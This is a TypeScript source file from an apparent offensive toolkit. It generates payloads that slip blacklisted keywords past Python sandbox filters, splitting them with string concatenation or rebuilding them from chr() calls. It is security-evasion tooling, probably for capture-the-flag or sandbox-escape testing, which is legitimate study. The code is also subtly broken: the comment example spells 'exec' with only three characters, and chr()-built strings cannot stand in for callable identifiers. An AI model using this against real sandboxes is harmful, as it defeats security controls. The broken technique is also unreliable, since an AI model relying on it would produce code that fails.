import type { LimitationState, PayloadResult } from '../../types';
import type { GeneratorOptions, PayloadGenerator } from '../types';
import { codeUsesBuiltins } from '../../utils/pythonBuiltins';

/**
 * Bypass keyword blacklists by splitting or encoding blacklisted words.
 *
 * When the blacklisted word appears inside a string literal, split it
 * with a string-concatenation seam at the midpoint:
 *   'os'              → 'o'+'s'
 *   '__import__'      → '__imp'+'ort__'
 *
 * When the blacklisted word is part of a bare identifier, reconstruct
 * it with chr() calls so the word never appears contiguously:
 *   exec('ls')        → chr(101)+chr(120)+chr(99)('ls')
 *
 * String-detection uses a simple odd/even quote-count heuristic.
 */
function generate(code: string, limitations: LimitationState, _options?: GeneratorOptions): PayloadResult | null {
  // Skip if builtins are blocked and user code requires them
  if (limitations.keywordBlacklist.includes('__builtins__') && codeUsesBuiltins(code)) {
    return null;
  }

  if (limitations.keywordBlacklist.length === 0) return null;

  // Sort longer keywords first so a partial-substring match doesn't
  // consume part of a longer keyword.
  const sorted = [...limitations.keywordBlacklist].sort((a, b) => b.length - a.length);
  const escaped = sorted.map((kw) => kw.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'));
  const re = new RegExp(`(${escaped.join('|')})`, 'g');

  const payload = code.replace(re, (match: string, offset: number) => {
    const before = code.slice(0, offset);
    const singleQuotes = (before.match(/'/g) || []).length;
    const doubleQuotes = (before.match(/"/g) || []).length;
    const inString = singleQuotes % 2 === 1 || doubleQuotes % 2 === 1;
    if (inString) {
      const mid = Math.ceil(match.length / 2);
      return `${match.slice(0, mid)}'+'${match.slice(mid)}`;
    }
    return match.split('').map((c) => `chr(${c.charCodeAt(0)})`).join('+');
  });

  if (limitations.maxLength > 0 && payload.length > limitations.maxLength) return null;

  return { payload, technique: 'keywordBlacklist', category: 'bypass' };
}

export const bypassKeywordBlacklist: PayloadGenerator = {
  name: 'bypassKeywordBlacklist',
  description: 'Split blacklisted keywords with string concatenation',
  category: 'bypass',
  generate,
};
